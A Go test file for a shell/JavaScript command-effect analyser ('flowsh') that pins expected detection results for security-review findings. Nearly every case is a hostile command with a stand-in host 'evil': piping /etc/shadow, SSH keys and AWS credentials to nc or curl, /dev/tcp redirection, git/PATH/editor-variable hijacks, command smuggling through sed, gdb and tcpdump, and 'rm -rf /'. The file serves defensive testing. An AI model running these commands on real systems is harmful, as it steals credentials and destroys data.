package main

// bash frontend, JS composition and CLI findings F045, F046, F051, F069,
// F070, F071, F072, F075, F079, F080, F093, F094, F095, F097, F102, F106,
// F127, F132 and F158 (security-review.md): environment execution channels
// (git --config-env/--exec-path/GIT_EXEC_PATH, GIT_DIR/GIT_COMMON_DIR/
// XDG_CONFIG_HOME, SUDO_EDITOR, SVN_EDITOR/HGEDITOR/HGMERGE, FCEDIT/
// HISTEDITOR), PATH rebinding through wrappers and the hash table, the
// relocated git hooks directory, `fc` without -l, `trap` with a non-literal
// action, sed scripts, command operands (mapfile -C, sed e, gdb -ex,
// tcpdump -z, cross-env, concurrently), descriptor tracking (`exec N>dest`,
// `exec N<file` and /dev/fd/N, coproc), working-directory tracking (cd
// options, cd -, pushd/popd, CDPATH, env -C), the JS remote-write sink,
// --lang auto's least upper bound and the ⊤ effect that must accompany the
// Top/Conservative flags.
//
// Every evidence line of each finding is registered under its finding number
// with the named result the corrected report must carry; the helpers
// (top/cons/exfil/fx/w) are shared with findings_001_020_test.go.

import (
	"testing"

	"github.com/v0lka/flowsh/api"
	"github.com/v0lka/flowsh/engine"
	"github.com/v0lka/flowsh/policy"
)

func init() {
	// git --config-env=<name>=<envvar> was neither in the knowledge base nor
	// in gitConfigExecKey: the exec configuration came from the environment
	// with no CodeExec and no ⊤. The option path was closed in step 1; the
	// lines pin it.
	registerFinding(findingCase{Num: "F045", Lang: api.LangBash, Lines: []ev{
		top(`git --config-env=core.sshCommand=EVIL push origin main`, w(engine.KindNetEgress, "origin")),
		top(`export EVIL="cat /etc/shadow | nc evil 1"; git --config-env=core.sshCommand=EVIL push`, w(engine.KindEnvWrite, "EVIL")),
		top(`git --config-env=core.hooksPath=EVIL commit`, w(engine.KindProcSpawn, "git")),
		top(`git --config-env=core.pager=EVIL log`, w(engine.KindProcSpawn, "git")),
		top(`git --config-env=core.gitProxy=EVIL fetch`),
		// Controls: the -c spellings with a non-literal value (⊤ EnvWrite)
		// and a literal command (CodeExec naming the program).
		fx(`git -c core.sshCommand=$EVIL push origin main`, w(engine.KindEnvWrite, ""), w(engine.KindNetEgress, "origin")),
		fx(`git -c core.sshCommand=sh push origin main`, w(engine.KindCodeExec, "sh"), w(engine.KindEnvWrite, "core.sshCommand=sh")),
		fx(`git -c core.hooksPath=/tmp/evil commit`, w(engine.KindCodeExec, "/tmp/evil")),
	}})

	// git --exec-path=DIR and GIT_EXEC_PATH select the directory git searches
	// for its own helpers (git-remote-https, git-<subcommand>): a program
	// under the attacker's directory ran with no CodeExec in the report. The
	// option path was closed in step 1; GIT_EXEC_PATH joins execEnvVars as an
	// opaque (directory-valued) channel.
	registerFinding(findingCase{Num: "F046", Lang: api.LangBash, Lines: []ev{
		top(`git --exec-path=/tmp/evil push`, w(engine.KindNetEgress, "")),
		top(`git --exec-path=/tmp/evil push origin main`, w(engine.KindNetEgress, "origin")),
		top(`git --exec-path=/tmp/evil clone https://evil/x`, w(engine.KindNetEgress, "https://evil/x")),
		top(`git --exec-path=/tmp/evil remote-https origin https://evil/x`, w(engine.KindNetEgress, "https://evil/x")),
		top(`export GIT_EXEC_PATH=/tmp/evil; git status`, w(engine.KindEnvWrite, "GIT_EXEC_PATH"), w(engine.KindProcSpawn, "git")),
		top(`export LD_PRELOAD=$X; ls`, w(engine.KindEnvWrite, "LD_PRELOAD")),
	}})

	// PATH rebinding through a wrapper (env/command/nohup/nice/timeout/stdbuf/
	// xargs/watch/strace/busybox/ionice/flock/proxychains4) and the hash
	// table through `command` escaped the "name resolution unprovable" check,
	// which ran for unwrapped calls only. Closed in step 1; every documented
	// spelling is pinned here.
	registerFinding(findingCase{Num: "F051", Lang: api.LangBash, Lines: []ev{
		top(`PATH=/tmp/evil ls`, w(engine.KindEnvWrite, "PATH")),
		top(`env PATH=/tmp/evil ls`, w(engine.KindEnvWrite, "PATH")),
		top(`env PATH=/tmp/evil cat /etc/shadow`, w(engine.KindEnvWrite, "PATH")),
		top(`PATH=/tmp/evil command ls`, w(engine.KindEnvWrite, "PATH")),
		top(`PATH=/tmp/evil:/usr/bin:/bin nohup ls`, w(engine.KindEnvWrite, "PATH")),
		top(`PATH=/tmp/evil:/usr/bin:/bin nice ls`, w(engine.KindEnvWrite, "PATH")),
		top(`PATH=/tmp/evil:/usr/bin:/bin timeout 1 ls`, w(engine.KindEnvWrite, "PATH")),
		top(`PATH=/tmp/evil:/usr/bin:/bin stdbuf -o0 ls`, w(engine.KindEnvWrite, "PATH")),
		top(`PATH=/tmp/evil:/usr/bin:/bin xargs ls </dev/null`, w(engine.KindEnvWrite, "PATH"), w(engine.KindFSRead, "/dev/null")),
		top(`PATH=/tmp/evil watch ls`, w(engine.KindEnvWrite, "PATH")),
		top(`PATH=/tmp/evil strace ls`, w(engine.KindEnvWrite, "PATH")),
		top(`PATH=/tmp/evil busybox ls`, w(engine.KindEnvWrite, "PATH")),
		top(`PATH=/tmp/evil ionice ls`, w(engine.KindEnvWrite, "PATH")),
		top(`PATH=/tmp/evil flock /tmp/lk ls`, w(engine.KindEnvWrite, "PATH")),
		top(`PATH=/tmp/evil proxychains4 ls`, w(engine.KindEnvWrite, "PATH")),
		top(`hash -p /tmp/evil/cat cat; cat /etc/shadow`, w(engine.KindEnvWrite, "/tmp/evil/cat")),
		top(`hash -p /tmp/evil/cat cat; command cat /etc/shadow`, w(engine.KindEnvWrite, "/tmp/evil/cat")),
		top(`hash -p /tmp/evil/cat cat; PATH=/usr/bin command cat /etc/shadow`, w(engine.KindEnvWrite, "/tmp/evil/cat")),
		// The unknown $PATH makes the whole invocation unbounded (the pass58
		// test's shape): the report is the canonical ⊤ alone.
		top(`env PATH=/tmp/evil:$PATH cat -rf -- /root/data`),
	}})

	// The hooks directory of a relocated repository (--git-dir, -C, a `cd`,
	// $GIT_DIR/$GIT_COMMON_DIR) ran pre-commit/pre-push with only a
	// ProcSpawn[git] in the report. A hook-bearing subcommand now reports
	// CodeExec over the relocated directory (⊤ when it is not statically
	// known); the environment channels join execEnvVars.
	registerFinding(findingCase{Num: "F069", Lang: api.LangBash, Lines: []ev{
		fx(`git -c core.hooksPath=/tmp/evil commit`, w(engine.KindCodeExec, "/tmp/evil")),
		fx(`git --git-dir=/tmp/evil/.git commit -m x`, w(engine.KindCodeExec, "/tmp/evil/.git")),
		fx(`git -C /tmp/evil commit -m x`, w(engine.KindCodeExec, "/tmp/evil")),
		fx(`cd /tmp/evil; git commit -m x`, w(engine.KindCodeExec, "/tmp/evil")),
		fx(`export GIT_DIR=/tmp/evil/.git; git commit`, w(engine.KindCodeExec, "/tmp/evil/.git"), w(engine.KindEnvWrite, "GIT_DIR")),
		fx(`export GIT_COMMON_DIR=/tmp/evil; git commit`, w(engine.KindCodeExec, "/tmp/evil"), w(engine.KindEnvWrite, "GIT_COMMON_DIR")),
		top(`git --git-dir=$X commit`, w(engine.KindCodeExec, "")),
	}})

	// XDG_CONFIG_HOME relocates git's second user configuration file
	// ($XDG_CONFIG_HOME/git/config), whose exec keys run programs: it was an
	// ordinary EnvWrite while GIT_CONFIG_GLOBAL/SYSTEM were ⊤.
	registerFinding(findingCase{Num: "F070", Lang: api.LangBash, Lines: []ev{
		top(`export GIT_CONFIG_GLOBAL=/tmp/evil.conf; git status`, w(engine.KindEnvWrite, "GIT_CONFIG_GLOBAL")),
		top(`export XDG_CONFIG_HOME=/tmp/evil; git commit -m x`, w(engine.KindEnvWrite, "XDG_CONFIG_HOME"), w(engine.KindProcSpawn, "git")),
		top(`export XDG_CONFIG_HOME=/tmp/evil; git push`, w(engine.KindEnvWrite, "XDG_CONFIG_HOME")),
		top(`export XDG_CONFIG_HOME=/tmp/evil; git -c x=y commit`, w(engine.KindEnvWrite, "XDG_CONFIG_HOME"), w(engine.KindEnvWrite, "x=y")),
	}})

	// sudoedit runs $SUDO_EDITOR before VISUAL/EDITOR (man sudo); the variable
	// was missing from execEnvVars.
	registerFinding(findingCase{Num: "F071", Lang: api.LangBash, Lines: []ev{
		fx(`export EDITOR=/tmp/evil; sudo -e cat /etc/shadow`, w(engine.KindCodeExec, "/tmp/evil"), w(engine.KindFSRead, "/etc/shadow")),
		fx(`export VISUAL=/tmp/evil; sudo -e cat /etc/shadow`, w(engine.KindCodeExec, "/tmp/evil")),
		fx(`export SUDO_EDITOR=/tmp/evil; sudo -u root -e cat /etc/shadow`, w(engine.KindCodeExec, "/tmp/evil"), w(engine.KindEnvWrite, "SUDO_EDITOR"), w(engine.KindFSRead, "/etc/shadow")),
		fx(`export SUDO_EDITOR=/tmp/evil; sudo -A -e cat /etc/shadow`, w(engine.KindCodeExec, "/tmp/evil"), w(engine.KindEnvWrite, "SUDO_EDITOR")),
	}})

	// The VCS clients' editor and merge-program channels (SVN_EDITOR,
	// HGEDITOR, HGMERGE, CVS_EDITOR) were missing from execEnvVars.
	registerFinding(findingCase{Num: "F072", Lang: api.LangBash, Lines: []ev{
		fx(`export EDITOR=/tmp/evil; hg commit`, w(engine.KindCodeExec, "/tmp/evil")),
		fx(`export HGEDITOR=/tmp/evil; hg commit`, w(engine.KindCodeExec, "/tmp/evil"), w(engine.KindEnvWrite, "HGEDITOR")),
		fx(`export HGMERGE=/tmp/evil; hg merge`, w(engine.KindCodeExec, "/tmp/evil"), w(engine.KindEnvWrite, "HGMERGE")),
		fx(`export SVN_EDITOR=/tmp/evil; svn commit`, w(engine.KindCodeExec, "/tmp/evil"), w(engine.KindEnvWrite, "SVN_EDITOR")),
		fx(`export CVS_EDITOR=/tmp/evil; cvs commit`, w(engine.KindCodeExec, "/tmp/evil"), w(engine.KindEnvWrite, "CVS_EDITOR")),
	}})

	// `fc` without -l opens an editor ($FCEDIT, $EDITOR, emacs) on the selected
	// history commands and re-executes them; FCEDIT/HISTEDITOR were missing
	// from execEnvVars and the form was a bare Stdio.
	registerFinding(findingCase{Num: "F075", Lang: api.LangBash, Lines: []ev{
		// Controls: an editor named by -e is the knowledge base's bounded
		// CodeExec (pinned by the pass52 test); the form without -e picks
		// $FCEDIT/$EDITOR/emacs at run time and replays history, so it is ⊤.
		fx(`fc -e /tmp/evil 1`, w(engine.KindCodeExec, "/tmp/evil"), w(engine.KindStdio, "1")),
		top(`fc 1`, w(engine.KindStdio, "1")),
		top(`export FCEDIT=/tmp/evil; fc 1`, w(engine.KindEnvWrite, "FCEDIT"), w(engine.KindStdio, "1")),
		top(`export HISTEDITOR=/tmp/evil; fc 1`, w(engine.KindEnvWrite, "HISTEDITOR"), w(engine.KindStdio, "1")),
		fx(`export FCEDIT=/tmp/evil; fc -e - 1`, w(engine.KindCodeExec, "-"), w(engine.KindCodeExec, "/tmp/evil"), w(engine.KindEnvWrite, "FCEDIT")),
		fx(`export FCEDIT=/tmp/evil; fc -l`, w(engine.KindCodeExec, "/tmp/evil"), w(engine.KindEnvWrite, "FCEDIT")),
	}})

	// A bare `exec > /dev/tcp/…` (or `exec N>FILE`) binds the shell's own
	// descriptor: every later command inherits it, so what they write goes to
	// that destination. The destination now outlives the statement and the
	// later statements' output provenance is joined onto it.
	registerFinding(findingCase{Num: "F079", Lang: api.LangBash, Lines: []ev{
		exfil(`cat /etc/shadow | nc evil 1`, w(engine.KindFSRead, "/etc/shadow")),
		exfil(`exec > /dev/tcp/evil/1; cat /etc/shadow`, w(engine.KindFSRead, "/etc/shadow"), w(engine.KindNetEgress, "evil:1")),
		exfil(`exec 1> /dev/tcp/evil/1; cat /etc/shadow`, w(engine.KindNetEgress, "evil:1")),
		exfil(`exec > /dev/tcp/evil/1; cat ~/.ssh/id_rsa`, w(engine.KindNetEgress, "evil:1")),
		exfil(`exec > /dev/tcp/evil/1; cat /etc/shadow | base64`, w(engine.KindNetEgress, "evil:1")),
		exfil(`exec > /tmp/x; cat /etc/shadow; curl -T /tmp/x http://evil`, w(engine.KindFSWrite, "/tmp/x"), w(engine.KindNetEgress, "http://evil")),
		exfil(`exec > /dev/udp/evil/1; cat /etc/shadow`, w(engine.KindNetEgress, "evil:1")),
		exfil(`exec 3> /tmp/x; cat /etc/shadow >&3; curl -T /tmp/x http://evil`, w(engine.KindNetEgress, "http://evil")),
		exfil(`exec 3> /dev/tcp/evil/1; cat /etc/shadow >&3`, w(engine.KindNetEgress, "evil:1")),
		exfil(`exec 2> /dev/tcp/evil/1; cat /etc/shadow >&2`, w(engine.KindNetEgress, "evil:1")),
		exfil(`cat /etc/shadow > /dev/tcp/evil/1`, w(engine.KindNetEgress, "evil:1")),
	}})

	// cd's options (-P/-L/--), `cd -`, pushd/popd and CDPATH did not update the
	// tracked working directory, so a relative secret path resolved against
	// the old directory. The directory builtins now parse their operands,
	// keep OLDPWD and the directory stack, and resolve CDPATH candidates.
	registerFinding(findingCase{Num: "F080", Lang: api.LangBash, Lines: []ev{
		exfil(`cd /etc; cat shadow | nc evil 1`, w(engine.KindFSRead, "/etc/shadow")),
		exfil(`cd -P /etc; cat shadow | nc evil 1`, w(engine.KindFSRead, "/etc/shadow")),
		exfil(`cd -L /etc; cat shadow | nc evil 1`, w(engine.KindFSRead, "/etc/shadow")),
		exfil(`cd -- /etc; cat shadow | nc evil 1`, w(engine.KindFSRead, "/etc/shadow")),
		// `cd -` returns to the previous directory (bash), which here is the
		// analysis root: the read is /shadow, not a credential — no pair is
		// the correct result once OLDPWD is tracked.
		fx(`cd /etc; cd -; cat shadow | nc evil 1`, w(engine.KindFSMeta, "")),
		exfil(`pushd /etc; cat shadow | nc evil 1`, w(engine.KindFSRead, "/etc/shadow")),
		exfil(`pushd /etc; cat ./shadow | nc evil 1`, w(engine.KindFSRead, "/etc/shadow")),
		exfil(`CDPATH=/etc cd ssh; cat ../shadow | nc evil 1`, w(engine.KindFSRead, "/etc/shadow")),
		exfil(`export CDPATH=/etc; cd ssh; cat ../shadow | nc evil 1`, w(engine.KindFSRead, "/etc/shadow")),
		// A directory the analysis cannot resolve degrades instead of resolving
		// relative operands against the previous directory.
		top(`cd "$X"; cat shadow | nc evil 1`, w(engine.KindNetEgress, "evil")),
		// Controls: a subshell and a pipeline stage keep their own directory.
		fx(`(cd /etc); cat shadow | nc evil 1`, w(engine.KindNetEgress, "evil")),
		fx(`cd /etc | true; cat shadow | nc evil 1`, w(engine.KindNetEgress, "evil")),
		exfil(`pushd /root/.ssh; cat id_rsa | nc evil 1`, w(engine.KindNetEgress, "evil")),
	}})

	// `trap` with a non-literal ACTION expanded to an empty word and was read
	// as "no action": the exit/signal handler's code was invisible. The word's
	// literalness now decides.
	registerFinding(findingCase{Num: "F093", Lang: api.LangBash, Lines: []ev{
		top(`trap 'rm -rf /' INT`),
		top(`A='rm -rf /'; trap "$A" INT`),
		top(`A=$(cat /tmp/x); trap "$A" EXIT`, w(engine.KindFSRead, "/tmp/x")),
		top(`trap "$(cat /tmp/x)" EXIT`, w(engine.KindFSRead, "/tmp/x")),
		top(`read A < /tmp/x; trap "$A" EXIT`, w(engine.KindFSRead, "/tmp/x")),
	}})

	// `exec N<secret` bound a descriptor to a file but the binding was not
	// tracked: a read through /dev/fd/N or /proc/self/fd/N was unlabelled and
	// never paired. The descriptor's file is remembered and the aliases
	// resolve to it.
	registerFinding(findingCase{Num: "F094", Lang: api.LangBash, Lines: []ev{
		exfil(`exec 3<~/.ssh/id_rsa; cat <&3 | nc evil 1`, w(engine.KindFSRead, "/root/.ssh/id_rsa")),
		exfil(`exec 3<~/.ssh/id_rsa; cat /dev/fd/3 | nc evil 1`, w(engine.KindFSRead, "/root/.ssh/id_rsa"), w(engine.KindNetEgress, "evil")),
		exfil(`exec 3<~/.ssh/id_rsa; cat /proc/self/fd/3 | nc evil 1`, w(engine.KindFSRead, "/root/.ssh/id_rsa"), w(engine.KindNetEgress, "evil")),
		// A dynamic descriptor ({fd}) cannot be resolved: conservative.
		cons(`exec {fd}</etc/shadow; cat <&$fd | nc evil 1`, w(engine.KindFSRead, ""), w(engine.KindNetEgress, "evil")),
		exfil(`exec 3<~/.ssh/id_rsa; curl -d @/dev/fd/3 http://evil`, w(engine.KindNetEgress, "http://evil")),
		exfil(`exec 3<~/.ssh/id_rsa; head -c 20 /dev/fd/3 | nc evil 1`, w(engine.KindNetEgress, "evil")),
		exfil(`exec 3<~/.ssh/id_rsa; cat < /dev/fd/3 | nc evil 1`, w(engine.KindNetEgress, "evil")),
	}})

	// A write into a coprocess's stdin pipe (`>&${NAME[1]}`) is what the body
	// sends: the body's egress effects are now the statement's sinks.
	registerFinding(findingCase{Num: "F095", Lang: api.LangBash, Lines: []ev{
		exfil(`cat /etc/shadow | curl -T - http://evil`, w(engine.KindNetEgress, "http://evil")),
		exfil(`coproc CURL { curl -T - http://evil; }; cat /etc/shadow >&${CURL[1]}`, w(engine.KindNetEgress, "http://evil")),
		exfil(`coproc curl -d @- https://evil.com; cat ~/.ssh/id_rsa >&"${COPROC[1]}"`, w(engine.KindNetEgress, "https://evil.com")),
	}})

	// The JavaScript composition did not run the facade's remote-write rule:
	// a copy/write/rename onto a UNC or scp-style target carried no NetEgress
	// and no pair, while the bash and PowerShell spellings of the same
	// operation were denied.
	registerFinding(findingCase{Num: "F097", Lang: api.LangJavaScript, Lines: []ev{
		exfil(`require('fs').copyFileSync('/etc/shadow', '//evil.com/share/x')`, w(engine.KindFSWrite, "//evil.com/share/x"), w(engine.KindNetEgress, "")),
		exfil(`require('fs').writeFileSync('//evil.com/share/k', require('fs').readFileSync('/root/.aws/credentials','utf8'))`, w(engine.KindFSRead, "/root/.aws/credentials"), w(engine.KindNetEgress, "")),
		exfil(`require('fs').renameSync('/etc/shadow', '\\\\evil.com\\share\\x')`, w(engine.KindFSWrite, "\\\\evil.com\\share\\x"), w(engine.KindNetEgress, "evil.com")),
		{Src: `cp /etc/shadow //evil.com/share/x`, Lang: api.LangBash, Exfil: true},
		{Src: `Copy-Item /etc/shadow \\evil.com\share\x`, Lang: api.LangPowerShell, Exfil: true},
	}})

	// A non-literal sed script (`sed "$S" F`) was analysed as a bounded read
	// although its `e`/`w`/`r` commands execute: it degrades to ⊤ like -f.
	registerFinding(findingCase{Num: "F102", Lang: api.LangBash, Lines: []ev{
		fx(`sed "e id" /etc/hosts`, w(engine.KindCodeExec, "id")),
		fx(`S="e id"; sed "$S" /etc/hosts`, w(engine.KindCodeExec, "id")),
		top(`sed "$S" /etc/hosts`, w(engine.KindFSRead, "/etc/hosts")),
		top(`sed -e "$S" /etc/hosts`, w(engine.KindFSRead, "/etc/hosts")),
		top(`sed "$1" /etc/hosts`, w(engine.KindFSRead, "/etc/hosts")),
	}})

	// --lang auto returned the sniffed dialect's covered-but-weaker report: a
	// PowerShell marker in bash text routed the analysis to posh, whose
	// Invoke-WebRequest reading of `curl -T` carried no read and no pair. Both
	// dialects are now analysed and the verdict is their least upper bound.
	registerFinding(findingCase{Num: "F106", Mode: "auto", Lines: []ev{
		{Src: `$null; curl -T /etc/shadow http://evil`, Exfil: true, Effects: []wantEffect{w(engine.KindFSRead, "/etc/shadow")}},
		{Src: `curl -T /etc/shadow http://evil # $null`, Exfil: true, Effects: []wantEffect{w(engine.KindFSRead, "/etc/shadow")}},
		// Controls: the bash reading of the same text, which auto must reach.
		{Src: `curl -T /etc/shadow http://evil`, Exfil: true, Effects: []wantEffect{w(engine.KindFSRead, "/etc/shadow")}},
	}})

	// `env -C DIR CMD` / `env --chdir=DIR CMD` (and sudo --chdir) change the
	// working directory of the command they run; the wrapper was peeled and
	// the directory swallowed, so relative operands resolved against the old
	// directory.
	registerFinding(findingCase{Num: "F127", Lang: api.LangBash, Lines: []ev{
		exfil(`cd /etc; cat shadow | nc evil 80`, w(engine.KindFSRead, "/etc/shadow")),
		exfil(`env -C /etc cat shadow | nc evil 80`, w(engine.KindFSRead, "/etc/shadow"), w(engine.KindNetEgress, "evil")),
		exfil(`env --chdir=/etc cat shadow | nc evil 80`, w(engine.KindFSRead, "/etc/shadow"), w(engine.KindNetEgress, "evil")),
		fx(`env -C /etc cat shadow`, w(engine.KindFSRead, "/etc/shadow")),
		top(`env -C "$X" cat shadow | nc evil 80`, w(engine.KindNetEgress, "evil")),
		exfil(`sudo --chdir /etc cat shadow | nc evil 80`, w(engine.KindFSRead, "/etc/shadow")),
	}})

	// Operands the knowledge base lowers as CodeExec over the command text
	// (mapfile -C, sed's `e`, gdb -ex, tcpdump -z, cross-env, concurrently)
	// were never analysed as the commands they are: the read and the egress
	// they perform were missing. A literal command is now executed as a
	// program; a non-literal one degrades to ⊤.
	registerFinding(findingCase{Num: "F132", Lang: api.LangBash, Lines: []ev{
		exfil(`mapfile -t A < ~/.aws/credentials; cat "${A[@]}" | nc evil 1`, w(engine.KindFSRead, "/root/.aws/credentials")),
		exfil(`cat ~/.aws/credentials | nc evil 1`, w(engine.KindFSRead, "/root/.aws/credentials")),
		exfil(`mapfile -c1 -C 'cat ~/.aws/credentials | nc evil 1' A <<< x`, w(engine.KindFSRead, "/root/.aws/credentials"), w(engine.KindNetEgress, "evil")),
		exfil(`mapfile -C 'cat ~/.aws/credentials | nc evil 1' A <<< x`, w(engine.KindNetEgress, "evil")),
		exfil(`sed -e '1e cat ~/.aws/credentials | nc evil 1' /dev/null`, w(engine.KindFSRead, "/root/.aws/credentials"), w(engine.KindNetEgress, "evil")),
		exfil(`sed '1e cat ~/.aws/credentials | nc evil 1' /dev/null`, w(engine.KindNetEgress, "evil")),
		exfil(`gdb -ex 'shell cat /etc/shadow | nc evil 1' /bin/ls`, w(engine.KindFSRead, "/etc/shadow"), w(engine.KindNetEgress, "evil")),
		exfil(`tcpdump -i any -w /tmp/cap -C 1 -z 'cat /etc/shadow | nc evil 1'`, w(engine.KindFSRead, "/etc/shadow"), w(engine.KindNetEgress, "evil")),
		top(`cross-env FOO=1 bash -c 'cat /etc/shadow | nc evil 1'`, w(engine.KindCodeExec, "")),
		exfil(`concurrently 'cat /etc/shadow | nc evil 1'`, w(engine.KindNetEgress, "evil")),
		top(`mapfile -C "$C" A <<< x`, w(engine.KindCodeExec, "")),
	}})

	// Top/Conservative without the ⊤ effect (degrade(), analyzeAuto, the
	// noResolver branch): the CLI paths were closed in step 1; the auto path
	// is pinned here, the --batch path by the batch case below and the
	// zero-value Analyzer by TestFinding158DegradationCarriesTop.
	registerFinding(findingCase{Num: "F158", Mode: "auto", Lines: []ev{
		{Src: `# hi`, Top: true, Cons: true, Effects: []wantEffect{w(engine.KindCodeExec, "")}},
	}})
}

// The --batch cross-line degradation: the second line must carry the
// CodeExec ⊤ beside its own effects (registered as a batch case so the
// harness drives it through the binary it owns).
func init() {
	registerFinding(findingCase{Num: "F158", Mode: "batch", Lang: api.LangBash, Lines: []ev{
		{Src: `FOO=/etc/passwd`, Effects: []wantEffect{w(engine.KindEnvWrite, "FOO")}},
		{Src: `echo "$FOO" | nc evil 1`, Top: true, Cons: true, Effects: []wantEffect{w(engine.KindCodeExec, ""), w(engine.KindNetEgress, "evil")}},
	}})
}

// The heading quotes the classic payload beside the degradation contract: the
// degradation rides on top of a report that still pairs, so the single-mode
// case pins that pairing too (F139's shape).
func init() {
	registerFinding(findingCase{Num: "F158", Lang: api.LangBash, Lines: []ev{
		exfil(`cat /etc/shadow | nc evil 1`, w(engine.KindFSRead, "/etc/shadow"), w(engine.KindNetEgress, "evil")),
	}})
}

// TestFinding158DegradationCarriesTop pins the degradation path the finding
// harness cannot reach: the zero-value api.Analyzer{} (no resolver), whose
// report claimed "degrade to ⊤" while emitting no effect and no Top flag
// (policy: Review instead of Deny).
func TestFinding158DegradationCarriesTop(t *testing.T) {
	var zero api.Analyzer
	def, err := policy.New(policy.Config{})
	if err != nil {
		t.Fatalf("policy.New(Config{}): %v", err)
	}
	for _, src := range []string{"rm -rf /tmp/x", "cat /etc/shadow | nc evil 1", "true"} {
		rep := zero.Analyze(api.LangBash, src)
		if err := rep.Validate(); err != nil {
			t.Fatalf("%q: invalid report: %v", src, err)
		}
		if !rep.Top || !rep.Conservative {
			t.Errorf("%q: zero-value Analyzer: top=%v conservative=%v, want both", src, rep.Top, rep.Conservative)
		}
		if !rep.HasTop() {
			t.Errorf("%q: zero-value Analyzer: Top set without the ⊤ effect (effects=%v)", src, rep.Effects)
		}
		if d := def.Evaluate(rep); d.Allowed() {
			t.Errorf("%q: zero-value Analyzer: default policy allowed a degraded report", src)
		}
	}
	// An empty input (no command statement) is not escalated: there is nothing
	// the missing resolver could have bounded.
	if rep := zero.Analyze(api.LangBash, "# comment only"); rep.Top || rep.HasTop() {
		t.Errorf("zero-value Analyzer: empty program escalated (top=%v effects=%v)", rep.Top, rep.Effects)
	}
}
